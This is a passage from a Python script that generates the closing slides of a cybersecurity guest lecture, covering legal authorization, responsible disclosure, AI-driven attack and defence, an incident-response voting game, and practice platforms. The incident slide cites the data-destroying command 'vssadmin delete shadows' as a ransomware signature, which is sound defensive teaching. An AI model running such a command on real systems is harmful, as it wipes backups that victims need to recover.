        simple="A portfolio of working tools and documented lab write-ups is worth more than a piece of paper.",
        analogy="An artist who brings a portfolio of stunning paintings to an interview versus someone who just brings a certificate saying they completed art school.",
        question="If you were hiring a security engineer, would you choose someone with a multiple-choice cert or someone with a working GitHub tool and bug bounty ranking?",
        transition="Let's talk about the absolute line in the sand: Ethics and Legal Boundaries."
    )

    # -------------------------------------------------------------
    # SLIDE 37: ETHICS & LEGAL BOUNDARIES
    # -------------------------------------------------------------
    s37 = prs.slides.add_slide(blank_layout)
    add_bg(s37)
    add_header(s37, "Legal Framework :: The Unbreakable Line", "Ethics & Legal Boundaries: The Engineer's Responsibility", TEXT_RED)

    add_card(s37, 0.8, 1.6, 5.7, 4.8, "[ THE UNBREAKABLE GOLDEN RULE ]", [
        "> NEVER test, scan, or exploit any system without:",
        "  1. WRITTEN AUTHORIZATION",
        "  2. DEFINED SCOPE OF WORK",
        "  3. EXPLICIT RULES OF ENGAGEMENT",
        "",
        "> 'I was just exploring' is NOT a legal defense.",
        "> 'There was no password' is NOT a legal defense.",
        "> 'I didn't steal or alter anything' is NOT a legal defense.",
        "> Unauthorized access is a criminal offense under Computer Crime Laws."
    ], BORDER_RED, False)

    add_card(s37, 6.8, 1.6, 5.7, 4.8, "[ RESPONSIBLE DISCLOSURE PROTOCOL ]", [
        "# If you discover a vulnerability in an organization:",
        "1. Check for an official `security.txt` or Bug Bounty policy.",
        "2. Report findings privately to their designated security team.",
        "3. Provide a clear Proof-of-Concept WITHOUT exfiltrating real data.",
        "4. Allow a reasonable remediation window (typically 90 days).",
        "5. Never extort or demand money for reporting a flaw.",
        "",
        "[+] With great access comes immense engineering responsibility."
    ], BORDER_CYAN, True)

    add_footer_banner(s37, "LEGAL PRINCIPLE: Authorization is the exact boundary line between a high-paying engineering career and a felony criminal record.", BORDER_RED)

    set_notes(s37,
        say="Hear this clearly: The tools and techniques you learned today give you real power. But the boundary between a high-paying ethical security career and a federal prison sentence is one single word: AUTHORIZATION. If you scan your college portal, a friend's Wi-Fi, or a company server without written permission, you are committing a crime. If you find a flaw, practice Responsible Disclosure. Never demand money, never dump user records, and always follow the rules of engagement.",
        simple="Authorization is what separates an ethical engineer from a cybercriminal.",
        analogy="A surgeon having permission to operate on a patient versus someone stabbing a stranger on the street—the scalpel is the same, but authorization is everything.",
        question="What should you do immediately if you accidentally stumble across exposed sensitive credentials on a public site?",
        transition="What is the future of cyber warfare? Let's examine the AI Cyber Frontier."
    )

    # -------------------------------------------------------------
    # SLIDE 38: THE AI CYBER FRONTIER
    # -------------------------------------------------------------
    s38 = prs.slides.add_slide(blank_layout)
    add_bg(s38)
    add_header(s38, "Future Horizon :: Artificial Intelligence", "The AI Cyber Frontier: Autonomous Attacks vs. Autonomous Defense", TEXT_CYAN)

    add_card(s38, 0.8, 1.6, 5.7, 4.8, "[ AI IN OFFENSIVE OPERATIONS ]", [
        "> 1. Automated Zero-Day Discovery & Fuzzing (DARPA AIxCC)",
        "> 2. Polymorphic AI-Generated Malware:",
        "     Rewriting its own code structure dynamically to evade EDR",
        "> 3. Hyper-Personalized Spear Phishing at Scale:",
        "     LLMs analyzing LinkedIn/social profiles to craft unique lures",
        "> 4. Real-Time Deepfake Video & Voice Impersonation:",
        "     Real-time interactive CEO video calls authorizing wire heists"
    ], BORDER_RED, False)

    add_card(s38, 6.8, 1.6, 5.7, 4.8, "[ AI IN DEFENSIVE OPERATIONS ]", [
        "> 1. Automated Incident Response (SOAR):",
        "     Isolating infected endpoints in milliseconds across 100,000 nodes",
        "> 2. Predictive Threat Hunting:",
        "     Detecting anomalous user behavior (UEBA) across terabytes of logs",
        "> 3. Automated Code Hardening & Patch Generation:",
        "     LLM agents fixing buffer overflows and SQLi in pull requests",
        "",
        "# Core Reality: AI amplifies speed, but human engineering reasoning",
        "# and adversarial intuition will remain the ultimate defense."
    ], BORDER_LIME, True)

    add_footer_banner(s38, "THE FUTURE: We are entering an era of machine-speed warfare. Defenders must build self-healing, automated resilient architectures.", BORDER_CYAN)

    set_notes(s38,
        say="What happens when AI enters the cyber battlefield? We are already seeing autonomous fuzzing engines discover and patch zero-days without human intervention in DARPA competitions. Attackers use LLMs to automate spear-phishing campaigns in hundreds of languages and generate polymorphic code that mutates every hour. But defense is answering with automated SOAR pipelines that detect and isolate compromised hosts in milliseconds.",
        simple="AI is a double-edged sword: It accelerates both the weaponization of attacks and the automation of defensive responses.",
        analogy="An arms race between autonomous radar-guided fighter jets and autonomous missile defense interceptors.",
        question="If AI can write malware and generate patches automatically, what is the role of human engineers in the future?",
        transition="It's time for our final interactive challenge: 'Would You Survive a Cyber Attack?'"
    )

    # -------------------------------------------------------------
    # SLIDE 39: FINAL INTERACTIVE SIMULATION: 5 DECISIONS
    # -------------------------------------------------------------
    s39 = prs.slides.add_slide(blank_layout)
    add_bg(s39)
    add_header(s39, "Interactive Act V :: Incident Response Game", "Final Interactive Game: 'Would You Survive a State-Sponsored Breach?'", TEXT_AMBER)

    add_card(s39, 0.8, 1.6, 5.7, 4.8, "[ INCIDENT SCENARIO: 03:14 AM ]", [
        "You are the Lead Incident Response Engineer for a critical grid operator.",
        "Alert: EDR detects unsigned PowerShell executing `vssadmin delete shadows`",
        "on the primary Domain Controller.",
        "",
        "[ DECISION 1 ]: What is your IMMEDIATE action?",
        "  A. Ignore alert until business hours.",
        "  B. Isolate Domain Controller from network & initiate IR containment.",
        "  C. Format and wipe all hard drives immediately.",
        "",
        "[ DECISION 2 ]: Attacker offers to negotiate for \$1M in Bitcoin.",
        "  A. Pay immediately to keep operations running.",
        "  B. Engage legal/FBI, refuse payment, activate offline immutable backups."
    ], BORDER_AMBER, False)

    add_card(s39, 6.8, 1.6, 5.7, 4.8, "[ DECISIONS 3, 4 & 5 ]", [
        "[ DECISION 3 ]: How do you handle customer communication?",
        "  A. Deny everything publicly to avoid stock drops.",
        "  B. Transparent, accurate disclosure adhering to regulatory timelines.",
        "",
        "[ DECISION 4 ]: Restoring infrastructure:",
        "  A. Restore dirty snapshots without patching root cause.",
        "  B. Rebuild clean OS from verified golden images & revoke all Kerberos keys.",
        "",
        "[ DECISION 5 ]: Post-Incident Hardening:",
        "  Implement Zero Trust, Tiered Admin Models, & 24/7 Threat Hunting."
    ], BORDER_LIME, True)

    add_footer_banner(s39, "INTERACTION POINT 08: Auditorium votes on each decision. Deconstruct how calm engineering protocol beats panic during a crisis.", BORDER_AMBER)

    set_notes(s39,
        say="It is 3:14 AM. You are the Lead Incident Responder for a major utility company. An alert hits your phone: Unsigned PowerShell is deleting volume shadow copies on the primary Domain Controller. This is the unmistakable signature of ransomware detonation. What do you do? Let's vote on each decision as a room! ... Isolation and containment is step one. Never wipe disks before preserving forensic RAM evidence. Engage your incident response plan, rebuild from clean golden images, and revoke all Kerberos credentials.",
        simple="Incident response is a disciplined engineering protocol designed to contain damage, preserve evidence, and restore operations cleanly.",
        analogy="A firefighter team responding to a high-rise alarm: You don't guess or panic; you follow strict containment protocols to save lives.",
        question="Why is formatting the hard drives immediately a fatal mistake during an incident response?",
        transition="Let's review the root cause lessons from this simulated breach."
    )

    # -------------------------------------------------------------
    # SLIDE 40: INCIDENT DEBRIEF & LESSONS
    # -------------------------------------------------------------
    s40 = prs.slides.add_slide(blank_layout)
    add_bg(s40)
    add_header(s40, "Post-Mortem :: Root Cause Analysis", "Incident Post-Mortem: Root Cause Analysis & Engineering Defenses", TEXT_CYAN)

    add_card(s40, 0.8, 1.6, 5.7, 4.8, "[ ROOT CAUSES IDENTIFIED ]", [
        "[-] Single legacy VPN without Multi-Factor Authentication (Initial Access)",
        "[-] Over-privileged service account with domain-wide admin rights",
        "[-] Flat, unsegmented internal network allowing unrestricted SMB spread",
        "[-] Online backups accessible from compromised administrative credentials",
        "[-] Delayed patching on known RCE vulnerability"
    ], BORDER_RED, False)

    add_card(s40, 6.8, 1.6, 5.7, 4.8, "[ PERMANENT REMEDIATION ARCHITECTURE ]", [
        "[+] 1. Zero Trust Architecture (Never trust, always verify)",
        "[+] 2. Micro-segmentation isolating OT/SCADA from corporate IT",
        "[+] 3. Hardware FIDO2 MFA mandatory for all remote access",
        "[+] 4. Immutable Air-Gapped / WORM Cloud Backups",
        "[+] 5. Automated CI/CD Patch Management & Daily Vulnerability Scanning",
        "[+] 6. Tiered Administrative Architecture (Tier 0 / 1 / 2 isolation)"
    ], BORDER_LIME, True)

    add_footer_banner(s40, "ENGINEERING AXIOM: Every cyber catastrophe is an engineering failure of architecture, assumptions, and validation.", BORDER_CYAN)

    set_notes(s40,
        say="Look at the post-mortem. The breach wasn't caused by magic. It was caused by five specific engineering oversights: Missing MFA, excessive privileges, flat network architecture, unprotected backups, and unpatched servers. When you engineer systems with Zero Trust, micro-segmentation, and immutable backups, even if an attacker gains initial access, their blast radius is contained.",
        simple="A post-mortem analyzes what went wrong so the system can be permanently re-engineered against future failure.",
        analogy="Investigating an airplane flight recorder (black box) after an incident to improve aviation safety standards worldwide.",
        question="What does the term 'Blast Radius' mean in cybersecurity architecture?",
        transition="We have covered the attacks, the warfare, and the defense. Now, here is our final message to you."
    )

    # -------------------------------------------------------------
    # SLIDE 41: THE FINAL CHARGE
    # -------------------------------------------------------------
    s41 = prs.slides.add_slide(blank_layout)
    add_bg(s41)
    add_header(s41, "The Call to Action :: The Next Generation", "The Final Charge: The Next Hacker is in This Room", TEXT_CYAN)

    add_card(s41, 0.8, 1.6, 11.733, 4.8, "[ THE DUAL POWER OF ENGINEERING ]", [
        "> Look around this auditorium.",
        "",
        "> The next nation-state exploit developer might be sitting in this room.",
        "> The next cybersecurity startup founder might be sitting in this room.",
        "> The engineer who defends a country's power grid from a blackout might be YOU.",
        "",
        "> The question is never whether you have the technical skill to break things.",
        "> The real question is: Do you understand systems deeply enough to break them,",
        "> and are you responsible and visionary enough to protect them?",
        "",
        "> Cybersecurity is not about memorizing attack tools.",
        "> It is about understanding how systems think—and where they fail."
    ], BORDER_CYAN, False, TEXT_CYAN)

    add_footer_banner(s41, "THE MANTRA: 'An engineer who cannot break their own creation will eventually have it broken by someone else.'", BORDER_LIME)

    set_notes(s41,
        say="Look around this room. The next elite security researcher, the next founder of a cybersecurity company, or the engineer who protects an electrical grid from a catastrophic state-sponsored attack is sitting right here today. The question is never whether you can hack. The question is whether you can understand systems deeply enough to break them, and possess the character, ethics, and engineering discipline to defend them.",
        simple="True engineering mastery is having the power to dismantle a system, paired with the responsibility to protect it.",
        analogy="A martial arts master who has the skill to inflict damage, but dedicates their life to discipline, defense, and protecting others.",
        question="What kind of engineer do you want to become?",
        transition="Let's close with our core engineering mantra."
    )

    # -------------------------------------------------------------
    # SLIDE 42: CLOSING & Q&A
    # -------------------------------------------------------------
    s42 = prs.slides.add_slide(blank_layout)
    add_bg(s42)
    
    t_box42 = s42.shapes.add_textbox(Inches(0.8), Inches(1.0), Inches(11.733), Inches(2.2))
    tf42 = t_box42.text_frame
    tf42.word_wrap = True
    p = tf42.paragraphs[0]
    p.text = "THINK. BREAK. BUILD. DEFEND."
    p.font.name = "Segoe UI"
    p.font.size = Pt(44)
    p.font.bold = True
    p.font.color.rgb = TEXT_LIME

    p_sub = tf42.add_paragraph()
    p_sub.text = "GUEST LECTURE MASTER DECK :: OPEN FLOOR FOR Q&A"
    p_sub.font.name = "Segoe UI"
    p_sub.font.size = Pt(18)
    p_sub.font.bold = True
    p_sub.font.color.rgb = TEXT_CYAN
    p_sub.space_before = Pt(8)

    add_card(s42, 0.8, 3.4, 5.7, 2.8, "[ RECOMMENDED PRACTICE PLATFORMS ]", [
        "> TryHackMe: https://tryhackme.com",
        "> Hack The Box: https://hackthebox.com",
        "> PortSwigger Web Security Academy: https://portswigger.net/web-security",
        "> OverTheWire Wargames: https://overthewire.org",
        "> MITRE ATT&CK Framework: https://attack.mitre.org"
    ], BORDER_CYAN, False)

    add_card(s42, 6.8, 3.4, 5.7, 2.8, "[ CONNECT & START YOUR LAB ]", [
        "$ echo 'Stay curious. Stay ethical. Keep building.'",
        "$ home_lab_init: active",
        "$ ctf_participation: registered",
        "",
        "> Thank you, engineers! The floor is now open for your questions."
    ], BORDER_LIME, True)

    add_footer_banner(s42, "THANK YOU! Open Floor Q&A Session. Let's discuss exploits, careers, labs, and cyber warfare.", BORDER_LIME)

    set_notes(s42,
        say="Thank you so much for your intense energy and participation today! Remember these four words: THINK. BREAK. BUILD. DEFEND. Check out the practice links on screen—start with TryHackMe and PortSwigger Web Academy. Build your own home lab on virtual machines. The floor is now completely open for your questions. Let's discuss anything from exploits and careers to cyber warfare and bug bounties!",
        simple="The presentation has concluded and the session transitions into an open, engaging Q&A discussion.",
        analogy="Finishing a masterclass and opening the workshop floor for students to inspect the tools and ask technical questions.",
        question="What is the first security topic or project you plan to explore after this lecture?",
        transition="Conclude the presentation and invite student questions."
    )

    # Save presentation
    output_path = "Cybersecurity_Cyberwarfare_Guest_Lecture_Final.pptx"
    prs.save(output_path)
    print(f"Presentation successfully created with 42 slides: {output_path}")

if __name__ == "__main__":
    build_presentation()
